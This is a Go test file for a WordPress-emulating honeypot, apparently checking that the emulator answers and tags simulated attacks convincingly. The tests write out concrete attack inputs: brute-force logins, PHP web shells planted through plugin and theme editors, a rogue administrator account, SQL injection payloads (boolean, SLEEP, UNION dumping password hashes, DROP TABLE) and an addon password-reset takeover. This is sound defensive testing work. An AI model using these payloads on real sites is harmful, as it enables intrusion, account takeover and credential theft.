package web

import (
	"encoding/json"
	"fmt"
	"html"
	"net/http"
	"net/url"
	"regexp"
	"slices"
	"strconv"
	"strings"
	"testing"
	"time"

	"github.com/the-it-dept/honeypot/internal/event"
)

// wpWith is an install with the blog on it, and with the plugins or without.
func wpWith(t *testing.T, addons bool) *browser {
	t.Helper()
	for i := range 400 {
		m := machine(fmt.Sprint("wordpress ", i), false)
		if m.Story.HasOn("wordpress", 80) && (newSite(openAs(t, m, 80).d, false).addons() != "") == addons {
			return openAs(t, m, 80)
		}
	}
	t.Fatal("no install is like that")
	return nil
}

// wpGuess tries passwords at the front door until one is right.
func (b *browser) wpGuess(user string) (in []string, tries int) {
	b.t.Helper()
	for n := 1; n <= 80; n++ {
		if r := b.do("POST", "/wp-login.php", fmt.Sprintf("log=%s&pwd=guess%d", user, n)); r.StatusCode == http.StatusFound {
			return r.cookie("wordpress_logged_in_"), n
		}
	}
	b.t.Fatalf("no password is right for %s", user)
	return nil, 0
}

// Who guesses in bulk gets in, but not at once with every name, and the one that was right stays right.
func TestGuessing(t *testing.T) {
	seen := map[int]bool{}
	for i := 0; len(seen) < 3 && i < 200; i++ {
		m := machine(fmt.Sprint("guess ", i), false)
		if !m.Story.HasOn("wordpress", 80) {
			continue
		}
		b := openAs(t, m, 80)
		who := newSite(b.d, false).writers()[0]
		b.check(b.do("POST", "/wp-login.php", "log=no-such-user&pwd=admin"), 200, "is not registered")
		b.check(b.do("POST", "/wp-login.php", "log="+who+"&pwd="), 200, "The password field is empty")
		_, n := b.wpGuess(who)
		seen[n] = true
		b.check(b.do("POST", "/wp-login.php", "log="+who+"&pwd=guess0"), 200, "is incorrect")
		b.check(b.do("POST", "/xmlrpc.php", rpc("wp.getUsersBlogs", who, fmt.Sprint("guess", n))), 200, "isAdmin")
		b.check(b.do("POST", "/xmlrpc.php", rpc("wp.getUsersBlogs", who, "guess0")), 200, "Incorrect username or password.")
	}
	if len(seen) < 3 {
		t.Errorf("it took %v guesses", seen)
	}
}

// What an administrator puts there is listed with the rest, off and then on, and who he makes has the place he gives him.
func TestAdministration(t *testing.T) {
	b := wpWith(t, false)
	s := newSite(b.d, false)
	in, _ := b.wpGuess(s.writers()[1])
	r := b.do("GET", "/wp-admin/plugins.php", "", in...)
	for _, p := range s.activePlugins() {
		b.check(r, 200, `class="active" data-plugin="`+p+`"`)
	}
	b.check(b.do("POST", "/wp-admin/plugin-editor.php", "plugin=zork/zork.php&file=zork/zork.php&newcontent="+url.QueryEscape("<?php\n/* Plugin Name: Zork\n * Version: 1.2 */\nif(isset($_GET['c']))system($_GET['c']);"), in...), 200, "File edited successfully")
	b.check(b.do("GET", "/wp-admin/plugins.php", "", in...), 200, `class="inactive" data-plugin="zork/zork.php"`, "<strong>Zork</strong>", "Version 1.2")
	b.check(b.do("GET", "/wp-admin/plugins.php?action=activate&plugin=zork%2Fzork.php", "", in...), 302)
	b.check(b.do("GET", "/wp-admin/plugins.php", "", in...), 200, `class="active" data-plugin="zork/zork.php"`)
	b.check(b.do("GET", "/wp-content/plugins/zork/zork.php?c=id", ""), 200, "uid=33(www-data)")
	b.check(b.do("POST", "/wp-admin/user-new.php", "action=createuser&user_login=reader1&pass1=x9&role=subscriber", in...), 302)
	b.check(b.do("GET", "/wp-admin/users.php", "", in...), 200, "<strong>"+s.writers()[1]+`</strong></td><td class="role column-role">Administrator`, `<strong>reader1</strong></td><td class="role column-role">Subscriber`)
	b.check(b.do("POST", "/xmlrpc.php", rpc("wp.getUsersBlogs", "reader1", "x9")), 200, "<name>isAdmin</name><value><boolean>0<")
}

var wpLinks = regexp.MustCompile(`(?:href="|<loc>|<link>)(http://[^"<]+)`)

// What the blog links to is there, and the old addresses lead to the new ones.
func TestPermalinks(t *testing.T) {
	b := wpWith(t, false)
	origin := "http://" + b.host
	seen, queue := map[string]bool{}, []string{"/", "/feed/", "/wp-sitemap.xml"}
	for len(queue) > 0 {
		at := queue[0]
		if queue = queue[1:]; seen[at] {
			continue
		}
		seen[at] = true
		r := b.get(at)
		if r.StatusCode != http.StatusOK && (at != "/xmlrpc.php?rsd" || r.StatusCode != http.StatusMethodNotAllowed) {
			t.Errorf("%s: %d", at, r.StatusCode)
		}
		for _, l := range wpLinks.FindAllStringSubmatch(r.body, -1) {
			if to, ok := strings.CutPrefix(html.UnescapeString(l[1]), origin); ok && !strings.HasSuffix(to, ".xsl") {
				queue = append(queue, max(to, "/"))
			}
		}
	}
	if len(seen) < 14 {
		t.Errorf("only %d addresses: %v", len(seen), seen)
	}
	s := newSite(b.d, false)
	post, writer := s.posts()[0], nicename(s.writers()[0])
	for from, to := range map[string]string{"/?author=1": "/author/" + writer + "/", "/?p=" + strconv.Itoa(post.id): post.path(), "/?page_id=2": s.posts()[2].path(), "/feed": "/feed/", "/?feed=rss2": "/feed/", "/author/" + writer: "/author/" + writer + "/"} {
		if r := b.get(from); r.StatusCode != http.StatusMovedPermanently || r.Header.Get("Location") != origin+to {
			t.Errorf("%s: %d %s, want %s", from, r.StatusCode, r.Header.Get("Location"), to)
		}
	}
	for _, p := range []string{"/?author=99", "/author/nobody/", "/?p=99999"} {
		b.check(b.get(p), 404, "Page not found")
	}
	for _, p := range []string{"/wp-json/batch/v1", "/?rest_route=/batch/v1", "/index.php?rest_route=/batch/v1"} {
		b.check(b.get(p), 404, "rest_no_route")
		b.check(b.do("POST", p, `{"requests":[]}`, "Content-Type", "application/json"), 207, `{"responses":[]}`)
	}
	b.check(b.get("/index.php/wp-json/wp/v2/users"), 404) // to nginx that is no script
	_, b = secured(t, "secured")
	b.check(b.get("/index.php/wp-json/wp/v2/users"), 200, "avatar_urls")
}

// A name with a dot in it has none in an address, and only what is there has a second page.
func TestWordPressNames(t *testing.T) {
	b := wpWith(t, false)
	for i := 0; !strings.Contains(newSite(b.d, false).writers()[1], "."); i++ {
		if m := machine(fmt.Sprint("wordpress dot ", i), false); m.Story.HasOn("wordpress", 80) {
			b = openAs(t, m, 80)
		}
	}
	name := newSite(b.d, false).writers()[1]
	slug := strings.ReplaceAll(name, ".", "-")
	b.check(b.get("/wp-json/wp/v2/users/2"), 200, `"name":"`+name+`"`, `"slug":"`+slug+`"`, `\/author\/`+slug+`\/"`)
	if to := b.check(b.get("/?author=2"), 301).Header.Get("Location"); to != "http://"+b.host+"/author/"+slug+"/" {
		t.Error(to)
	}
	b.check(b.get("/author/"+slug+"/"), 200)
	b.check(b.get("/author/"+name+"/"), 404)
	b.check(b.get("/wp-json/wp/v2/media?page=2"), 200, "[]")
	b.check(b.get("/wp-json/wp/v2/posts?page=2"), 400, "rest_post_invalid_page_number")
}

// batch is a batch of requests in which an address that is none puts the rest one place out, so the list of users is
// asked with the handler of the posts.
func batch(clause string) string {
	inner, _ := json.Marshal(map[string]any{"requests": []any{
		map[string]any{"method": "POST", "path": "///"},
		map[string]any{"method": "GET", "path": "/wp/v2/users?per_page=100&author_exclude=" + url.QueryEscape(clause)},
		map[string]any{"method": "GET", "path": "/wp/v2/posts"},
	}})
	return `{"requests":[{"method":"POST","path":"///"},{"method":"POST","path":"/wp/v2/posts","body":` + string(inner) + `},{"method":"POST","path":"/batch/v1","body":{"requests":[]}}]}`
}

func TestBatchInjection(t *testing.T) {
	b := wpWith(t, false)
	total := func(clause string) (int, time.Duration) {
		t.Helper()
		from := time.Now()
		r := b.check(b.do("POST", "/?rest_route=/batch/v1", batch(clause), "Content-Type", "application/json"), 207)
		took := time.Since(from)
		if !r.tagged("exploit:wp2shell") && !slices.ContainsFunc(r.log, func(e event.Event) bool { return strings.Contains(fmt.Sprint(e.Tags, e.Data), "wp2shell") }) {
			t.Error("it has no tag")
		}
		var v struct {
			Responses []struct {
				Body struct {
					Responses []struct {
						Body []any
					}
				}
			}
		}
		dec := regexp.MustCompile(`"body":\{"code"`).ReplaceAllString(r.body, `"was":{"code"`)
		if err := json.Unmarshal([]byte(dec), &v); err != nil || len(v.Responses) < 2 || len(v.Responses[1].Body.Responses) < 2 {
			t.Fatalf("%v: %s", err, r.body)
		}
		return len(v.Responses[1].Body.Responses[1].Body), took
	}
	for _, c := range []struct {
		clause string
		some   bool
	}{
		{"0) AND (1=1", true}, {"0) AND (1=2", false},
		{"0) AND (ASCII(SUBSTRING(DATABASE(),1,1))>64", true}, {"0) AND (ASCII(SUBSTRING(DATABASE(),1,1))>250", false},
		{"0) AND (SELECT COUNT(*) FROM wp_users)=(2", true}, {"0) AND nonsense((1", false},
		{"0) AND 1=1; DROP TABLE wp_posts -- -", false}, {"1,2,3", false},
	} {
		if n, _ := total(c.clause); n > 0 != c.some {
			t.Errorf("%s: %d posts", c.clause, n)
		}
	}
	if _, took := total("0) AND (SELECT 1 FROM (SELECT SLEEP(1))x)=(1"); took < time.Second || took > 10*time.Second {
		t.Errorf("a second of sleep took %s", took)
	}
	// Rows of another table come out as posts.
	union := strings.Replace(batch("0) UNION ALL SELECT ID+900,1,'2026-01-02 03:04:05','2026-01-02 03:04:05',CONCAT(user_login,0x3a,LEFT(user_pass,4)),'','','publish','open','open','','x','','','2026-01-02 03:04:05','2026-01-02 03:04:05','',0,'',0,'post','',0 FROM wp_users-- -"),
		"/wp/v2/users?per_page=100", "/wp/v2/posts/99999?orderby=none\\u0026per_page=500", 1)
	b.check(b.do("POST", "/wp-json/batch/v1", union, "Content-Type", "application/json"), 207, `"id":901,`, newSite(b.d, false).writers()[0]+":$wp$")
	// Asked by itself, the parameter is looked at.
	b.check(b.get("/wp-json/wp/v2/posts?author_exclude="+url.QueryEscape("0) OR (1=1")), 400, "rest_invalid_param")
}

// A batch in a batch, and a long one, end.
func TestBatchBounds(t *testing.T) {
	b := wpWith(t, false)
	in := `{"requests":[]}`
	for range 6 {
		one := `{"method":"POST","path":"/wp/v2/posts","body":` + in + `}`
		in = `{"requests":[{"method":"POST","path":"///"},` + one + `,` + one + `,{"method":"POST","path":"/batch/v1"}]}`
	}
	b.check(b.do("POST", "/wp-json/batch/v1", in, "Content-Type", "application/json"), 207)
	b.check(b.do("POST", "/wp-json/batch/v1", `{"requests":[`+strings.Repeat(`{"path":"/wp/v2/posts"},`, 25)+`{"path":"/wp/v2/posts"}]}`, "Content-Type", "application/json"), 400, "at most 25")
}

// The password that a visitor sets by way of the plugin is right for him at the front door, and there is a way on.
func TestAddonsTakeover(t *testing.T) {
	b := wpWith(t, true)
	b.check(b.get(wpAddons+"readme.txt"), 200, "Stable tag: 5.")
	nonce := regexp.MustCompile(`"nonce":"(\w{10})"`).FindStringSubmatch(b.check(b.get("/"), 200, "eael-general-css").body)
	if nonce == nil {
		t.Fatal("the page has no nonce")
	}
	who := newSite(b.d, false).writers()[0]
	ask := func(user, nonce string) string {
		return url.Values{"action": {"login_or_register_user"}, "eael-resetpassword-submit": {"true"}, "page_id": {"124"}, "widget_id": {"224"}, "eael-resetpassword-nonce": {nonce}, "eael-pass1": {"Chosen!7"}, "eael-pass2": {"Chosen!7"}, "rp_login": {user}}.Encode()
	}
	b.check(b.do("POST", "/wp-admin/admin-ajax.php", ask(who, "0123456789")), 200, `"success":false`, "Security token did not match")
	b.check(b.do("POST", "/wp-admin/admin-ajax.php", ask("nobody-here", nonce[1])), 500)
	r := b.check(b.do("POST", "/wp-admin/admin-ajax.php", ask(who, nonce[1])), 200, `"success":true`)
	if l := r.of(event.Login); len(l) != 1 || l[0].Password != "Chosen!7" || !r.tagged("wordpress-takeover") {
		t.Errorf("recorded as %+v", l)
	}
	b.check(b.do("POST", "/wp-login.php", url.Values{"log": {who}, "pwd": {"Another!7"}}.Encode()), 200, "is incorrect")
	in := b.check(b.do("POST", "/wp-login.php", url.Values{"log": {who}, "pwd": {"Chosen!7"}}.Encode()), 302).cookie("wordpress_logged_in_")
	b.check(b.get("/wp-admin/", in...), 200, `{"root":"http:\/\/`+b.host+`\/wp-json\/","nonce":"`)
	editor := b.check(b.get("/wp-admin/theme-editor.php?file=index.php", in...), 200, "get_header", `name="newcontent"`)
	theme := regexp.MustCompile(`name="theme" value="([^"]+)"`).FindStringSubmatch(editor.body)
	b.check(b.do("POST", "/wp-admin/theme-editor.php", url.Values{"action": {"update"}, "file": {"zq.php"}, "theme": {theme[1]}, "newcontent": {"<?php system($_GET['c']);"}}.Encode(), in...), 200, "File edited successfully.")
	b.check(b.get("/wp-content/themes/"+theme[1]+"/zq.php?c=id"), 200, www)
	b.check(b.do("POST", "/wp-admin/user-new.php", "action=createuser&user_login=zq1&email=a@example.com&pass1=Mine!8&pass2=Mine!8&role=administrator", in...), 302, "users.php?update=add")
	b.check(b.get("/wp-admin/users.php", in...), 200, "zq1")
	b.check(b.do("POST", "/wp-login.php", "log=zq1&pwd=Mine!8"), 302)

	b = wpWith(t, false) // and where it is not installed, nothing says that it is
	b.check(b.get(wpAddons+"readme.txt"), 404)
	b.check(b.do("POST", "/wp-admin/admin-ajax.php", ask(who, nonce[1])), 400)
}
